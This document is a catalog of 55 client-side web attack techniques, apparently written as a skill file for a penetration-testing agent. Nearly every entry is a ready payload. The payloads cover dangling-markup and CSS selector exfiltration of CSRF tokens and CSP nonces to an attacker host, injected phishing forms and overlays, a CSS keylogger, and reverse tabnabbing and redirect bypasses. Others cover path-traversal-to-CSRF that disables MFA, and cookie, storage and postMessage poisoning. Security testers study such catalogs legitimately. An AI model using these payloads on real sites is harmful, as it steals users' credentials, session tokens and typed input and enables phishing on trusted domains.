# Client-Side-Misc Technique Catalog (50+)

The core of this skill. Each entry (`▸`) is a distinct technique with a payload
and when to use it. Grouped §A–§E. Foundation is PortSwigger (DOM-based: open
redirection, cookie manipulation, link manipulation, local file-path /
client-side path traversal; plus dangling markup), HackTricks, and
PayloadsAllTheThings; advanced entries draw on CSS-exfil research (xsleaks.dev,
Securitum, aszx87410/Huli), Doyensec CSPT2CSRF (2024), and OWASP. Replace
`//‹host›` with your own collaborator and demo on your own test accounts.

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

> **Count check:** §A 12 · §B 13 · §C 10 · §D 13 · §E 7 = **55** distinct
> techniques. Pick by sink (`01` family map) and context. Deep treatment per
> family in `02`/`04`/`05`/`06`.

---

## §A — HTML injection & content spoofing (scriptless) (`02`)

**▸ A1. Dangling-markup token exfil (unterminated `src`) ★.** Swallow following
HTML (incl. CSRF token) into a resource URL.
```html
<img src='//‹host›/leak?
```

**▸ A2. Dangling-markup via `<link>`/`<table background>`.** When `<img>` raw-`<`
is blocked by Chrome, other resource sinks still fire.
```html
<link rel=stylesheet href='//‹host›/leak?
<table background='//‹host›/leak?
```

**▸ A3. Dangling `<form><input value=` capture.** No close-quote needed; the
following markup becomes an input value, submitted to your host.
```html
<form action='//‹host›/leak'><input name=x value='
```

**▸ A4. `<base target>` dangling exfil (CSP-tight evasion) ★.** Captures markup
into the window name; read after a victim click. Beats `img-src 'none'` cases.
```html
<base target='
<!-- PortSwigger: evading CSP with DOM-based dangling markup -->
```

**▸ A5. `<base href>` relative-resource repoint ★.** Rewrite relative resource
URLs to your host (needs `base-uri` absent); escalates to script if a relative
`<script src>` follows → `../xss` H5.
```html
<base href='//‹host›/'>
```

**▸ A6. Injected phishing `<form>` (in-origin credential capture) ★.** Real cert,
real URL bar, no warning.
```html
<form action='//‹host›/c' method=POST><input name=u><input name=p type=password><button>Sign in</button></form>
```

**▸ A7. Full-page overlay phishing.** `style` attr or CSS injection to cover the
real UI with your form.
```html
<div style='position:fixed;inset:0;z-index:99999;background:#fff'>‹form›</div>
```

**▸ A8. Injected `<iframe>`/`srcdoc` content phishing.** Frame attacker content
inside the trusted page.
```html
<iframe src='//‹host›/fake-login' style=position:fixed;inset:0;width:100%;height:100%;border:0></iframe>
<iframe srcdoc='<form action=//‹host›/c><input name=p type=password></form>'></iframe>
```

**▸ A9. Meta-refresh scriptless redirect.** Forced navigation with no JS; survives
strict `script-src`.
```html
<meta http-equiv=refresh content='0;url=//‹host›/phish'>
```

**▸ A10. Content / text spoofing.** Only text renders — inject fake messages /
support numbers for phishing lures.
```
?error=Account locked. Call +1-555-‹attacker› to restore.
```

**▸ A11. Reflected File Download (RFD).** Trusted domain serves a victim-named
executable; `;`-segment sets the filename.
```
https://trusted.example/api/x;/setup.bat?cb=||calc||
```

**▸ A12. Relative Path Overwrite (RPO / PRSSI).** Path confusion makes a relative
`<link>` load a reflecting page parsed as CSS → bootstraps CSS injection (`04`).
```
https://trusted.example/app/page/   (relative theme.css resolves to the reflected page)
```

---

## §B — CSS injection & exfiltration (`04`)

**▸ B1. Attribute-selector char-by-char leak (prefix) ★.** Leak a hidden value one
char at a time; each match fires a background fetch.
```css
input[name=csrf][value^="a"]{background:url(//‹host›/leak?c=a)}
/* …repeat for every char; next round uses value^="aX" */
```

**▸ B2. Attribute-selector suffix leak (`$=`).** Recover from the end; combine with
prefix to halve rounds.
```css
input[name=token][value$="z"]{background:url(//‹host›/s?c=z)}
```

**▸ B3. `@import` staged/recursive exfil ★.** Host CSS that re-imports the next
stage from your server, leaking without re-injecting each round (blind pages).
```css
@import url(//‹host›/stage?known=);
```

**▸ B4. Font ligature + scrollbar width oracle ★.** `white-space:nowrap` + a custom
font with wide ligatures makes matched text overflow; a scrollbar `url()` reports
it — reads **text nodes**, not just attributes.
```css
/* load font where "ab" is an ultra-wide ligature; overflow → ::-webkit-scrollbar{background:url(//‹host›/ab)} */
```
[Securitum / cgvwzq css-scrollbar-attack; xsleaks.dev CSS injection].

**▸ B5. Font `unicode-range` char-presence oracle.** A `@font-face` scoped to one
codepoint only fetches when that char is rendered → leaks which chars are present.
```css
@font-face{font-family:x;src:url(//‹host›/has-A);unicode-range:U+0041}
```
[Masato Kinugawa, 2015].

**▸ B6. `:valid`/`:invalid`/`:checked` form oracle.** Style (and fetch) only when a
field validates — boolean exfil of form state without reading the value directly.
```css
input:valid{background:url(//‹host›/valid)}
input[value="‹guess›"]:focus{background:url(//‹host›/hit)}
```

**▸ B7. Read CSP nonce via attribute selector ★.** Leak a `<script nonce=…>` value
char-by-char → enables CSP bypass / script injection chain.
```css
script[nonce^="a"]{display:block;background:url(//‹host›/n?c=a)}
```
⚑ Works where the nonce is readable as an attribute (not all engines reflect it
post-parse; test). Chaining detail in `../xss` CSP-bypass.

**▸ B8. CSS keylogging (attribute-value on input) ★.** For inputs that mirror typed
value into the `value` attribute (some frameworks), each keystroke matches a new
selector → leaks typed text.
```css
input[value$="a"]{background:url(//‹host›/k?c=a)}  /* one rule per char */
```
[Maxichrome/LiveOverflow CSS keylogger concept].

**▸ B9. Built-in-font height oracle (no external font).** Two built-in fonts of
different heights as the boolean when external fonts are blocked by CSP.
```css
/* match → font-family:fontA (tall) ; element height change observed via a sized bg image */
```

**▸ B10. `@import` CSP/style-src staging.** When inline `<style>` is blocked but a
same-origin or allowed stylesheet host is permitted, pull the whole attack via
`@import`.
```css
@import '//‹allowed-host›/a.css';
```

**▸ B11. Dangling-markup + CSS injection combo.** Inject `<style>` whose unclosed
rule swallows following markup, or use CSS to hide the real page and show your
overlay (pairs with A7).
```html
<style>*{display:none}body::after{content:'‹fake ui›'}</style>
```

**▸ B12. `::before`/`content` content spoofing.** Inject visible fake text purely
via CSS (phishing without HTML injection).
```css
button::after{content:' — CALL +1-555-‹attacker›'}
```

**▸ B13. Resource-timing / lazy-load boolean exfil.** When only one fetch is
allowed, use image/`@import` load *timing* as a single bit (combine with selectors
for a slow but CSP-proof oracle).
```css
div[data-secret^="a"]{background:url(//‹host›/slow)}  /* measure load time */
```

---

## §C — Tabnabbing & navigation (`05`, cross-ref `../open-redirect`)

**▸ C1. Reverse tabnabbing via `target=_blank` (no `noopener`) ★.** Linked page
repoints the opener tab to a phishing clone.
```js
// on attacker page opened from victim's target=_blank link:
window.opener.location = 'https://trusted.example.evil/phish'
```
[OWASP Reverse Tabnabbing]. ⚑ Modern browsers imply `rel=noopener` for
`target=_blank`, so hunt **older browsers, `window.open()` without `noopener`,
and `rel` lists that drop it**.

**▸ C2. `window.open()` opener abuse.** JS-opened popups keep a live `opener` unless
`noopener` is passed; set `opener.location`.
```js
window.open('//‹host›/p')      // from trusted page → popup does window.opener.location=…
```

**▸ C3. `noopener`/`noreferrer` gap audit.** Find `target=_blank` / `window.open`
that omit `noopener` (or build the `rel` dynamically and drop it) → tabnabbing.
```html
<a target=_blank rel=noreferrer href=//ext>  <!-- noreferrer ≠ noopener in older engines -->
```

**▸ C4. Client-side open redirect from `location.hash`/param ★.** JS assigns a
source straight into navigation.
```js
// vuln: location = location.hash.slice(1)   or   location = new URLSearchParams(location.search).get('next')
#//‹host›/phish           ?next=//‹host›/phish
```

**▸ C5. `location.assign`/`.replace`/`.href` sink.** Same as C4 but via the method
forms; `.replace` also destroys history (stealthier).
```js
location.assign(userUrl)   location.replace(userUrl)   location.href=userUrl
```

**▸ C6. `javascript:`-scheme in a client redirect → XSS.** If the redirect sink
accepts `javascript:`, you have DOM XSS, not just redirect (hand to `../xss`).
```
?next=javascript:alert(document.domain)
```

**▸ C7. Protocol-relative / backslash / userinfo redirect bypass.** Defeat naive
`startsWith('/')` allowlists (full taxonomy in `../open-redirect`).
```
//‹host›     /\‹host›     https:/‹host›     https://trusted.example@‹host›     https://trusted.example%2f@‹host›
```

**▸ C8. Link manipulation — `a.href` hijack ★.** JS writes a source into a link's
href; victim clicks a "trusted" link that now points to you.
```js
// vuln: a.href = params.get('return')
?return=//‹host›/phish
```

**▸ C9. `form.action`/`button.formaction` hijack.** Steer a form submit (with its
credentials/CSRF token) to your host.
```js
form.action = params.get('cb')      // ?cb=//‹host›/collect
```

**▸ C10. `window.location` + `window.name` persistent redirect channel.** Seed
`window.name` from the opener, have the target's JS read it into a nav sink across
navigations.
```js
// opener: w.name='//‹host›/phish'; later target does location=window.name
```

---

## §D — DOM non-XSS data sinks (`06`)

**▸ D1. Client-side path traversal (CSPT) in `fetch`/XHR path ★.** A param/hash is
placed into a request **path**; `../` reroutes the authenticated request to another
endpoint.
```js
// vuln: fetch('/api/items/'+id)      id = ../../user/me/delete
/api/items/..%2f..%2fuser%2fme%2fdelete
```
[Doyensec CSPT2CSRF, 2024].

**▸ D2. CSPT → CSRF (CSPT2CSRF) ★.** Reroute the request to a **state-changing**
endpoint; the client auto-attaches cookies + any CSRF token the JS adds → forged
action that bypasses CSRF defenses.
```
# trigger a GET/POST sink whose path you steer to /api/account/mfa/disable
?redirect=/api/../account/mfa/disable
```
[Doyensec blog + whitepaper].

**▸ D3. CSPT secret-read (GET sink).** Reroute a fetch so a secret endpoint's
response lands in a DOM location you can read / exfil.
```js
fetch('/api/doc/'+name).then(r=>r.text()).then(show)   // name = ../../admin/keys
```

**▸ D4. `script.src`/dynamic-import path traversal.** User-controlled path segment
in a dynamically loaded script URL → load an unintended same-origin JS (→ `../xss`
if it executes attacker-influenced content).
```js
s.src = '/modules/'+name+'.js'    // name = ../../uploads/evil
```

**▸ D5. DOM cookie manipulation ★.** A source is written into `document.cookie` →
set/overwrite cookies (session fixation, feature flags, cache-key/parse abuse).
```js
// vuln: document.cookie = 'lang='+location.hash.slice(1)
#lang=en; path=/; domain=.trusted.example   (inject attributes/extra cookies)
```
[PortSwigger: DOM-based cookie manipulation].

**▸ D6. Cookie-jar overflow / shadowing.** Write many/duplicate cookies to evict or
shadow a security cookie, or pin a `__Host-`-lookalike (not `__Host-`) value.
```js
document.cookie='sess=attacker; path=/; ...'   // shadow app's sess read by name
```

**▸ D7. `localStorage` manipulation ★.** Source written into `localStorage` that a
later page load reads into a sink → stored client-side issue (DOM XSS if the sink
is script → `../xss`; else state poisoning).
```js
// vuln: localStorage.setItem('ret', params.get('ret'))  → later: location=localStorage.ret
?ret=//‹host›/phish
```

**▸ D8. `sessionStorage` / IndexedDB poisoning.** Same pattern scoped to the tab;
useful where the value seeds a wizard/next-step nav or renders later.
```js
sessionStorage.nextStep = params.get('step')   // later read into innerHTML/location
```

**▸ D9. `window.name` data channel ★.** Smuggle attacker data across a navigation
(survives cross-origin); feeds a redirect/innerHTML/eval sink on the target.
```js
// attacker page: name='payload'; location='https://trusted.example/consumer'
```

**▸ D10. `hashchange` data flow (non-script sink).** `onhashchange` routes
`location.hash` into a nav/cookie/DOM-text sink (if into markup/script → `../xss`).
```js
onhashchange=()=>document.title=location.hash   // or location=…, or document.cookie=…
```

**▸ D11. `postMessage` → non-script sink ★.** A weakly-origin-checked listener
writes `event.data` into `location`, `document.cookie`, storage, or a `fetch`
path (script sink → `../xss` E6).
```html
<iframe src=//trusted.example/widget onload="this.contentWindow.postMessage('//‹host›/phish','*')"></iframe>
```
⚑ Exploit weak checks: `origin.indexOf('trusted')>-1`, missing anchors,
`startsWith` on a controllable prefix.

**▸ D12. Client-side request forgery (same-origin fetch to derived path).** Client
JS issues a credentialed `fetch` to a relative/derived URL you influence → forge
in-session requests (the generalization of CSPT; pairs with D2).
```js
fetch(base+userControlled,{credentials:'include'})
```

**▸ D13. Prototype pollution → non-script client sink.** Pollute `Object.prototype`
so a library reads a gadget into a **navigation/fetch/cookie** sink (not script).
Primitive + gadget taxonomy belongs to `../prototype-pollution`; here it's the
non-XSS payoff.
```
?__proto__[url]=//‹host›/phish        (library later does location=opts.url)
```

---

## §E — Delivery, bootstrap & evasion

**▸ E1. CSS-injection bootstrap via RPO.** Use A12/RPO to get your reflection
parsed as a stylesheet when `<style>` is blocked but a same-origin sheet loads.

**▸ E2. Same-origin exfil channel (CSP-proof).** When your external host is blocked
by CSP resource directives, exfiltrate to a **same-origin** endpoint you can later
read (store-then-read), or via CSPT (D3). Avoids `connect-src`/`img-src` limits.

**▸ E3. Resource-directive pivoting.** Pick the exfil sink that the CSP *does*
allow: `font-src` (B5), `connect-src` (fetch), `img-src` (B1), `style-src`
(`@import`). Read the policy, choose the permitted loader.

**▸ E4. Click-to-fire wrappers.** Many scriptless leaks (A4 `<base target>`,
tabnabbing) need one click — wrap in a plausible "Continue"/"Download" link or
pair with `../clickjacking` to obtain the click.

**▸ E5. Dangling-iframe variant (Chrome ≥97).** When `<img src>` raw-`<` is blocked,
a dangling `<iframe>` can exfiltrate and can fire without a click even with
`img-src` removed.
[PortSwigger: bypassing CSP with dangling iframes].

**▸ E6. Charset / sniffing bootstrap.** Missing `nosniff` + sniffable body lets an
"API"/upload render as HTML or parse as CSS — bootstraps HTML/CSS injection
(overlaps RFD A11, RPO A12; file-upload angle in `../file-upload`).

**▸ E7. Second-order / stored client-side.** Plant the value where a *later* page
load reads it into a client sink (storage D7, a stored profile field rendered via
`innerHTML` inert). The injection and the render are different requests — test the
render surface, not just the echo.

---

## Choosing fast

- Script runs? → not here; `../xss`.
- Markup renders inert? → §A (and `02`). Strict CSP? → A4/A5 + §E.
- `style`/`<style>`/CSS attr? → §B (and `04`). Need to read a secret? → B1/B7.
- A navigation/link/opener? → §C (and `05`; redirect bypasses → `../open-redirect`).
- JS reads your param/hash into fetch-path/cookie/storage/name? → §D (and `06`).
- Blocked exfil host / no inline style? → §E (bootstrap + CSP-aware channel).
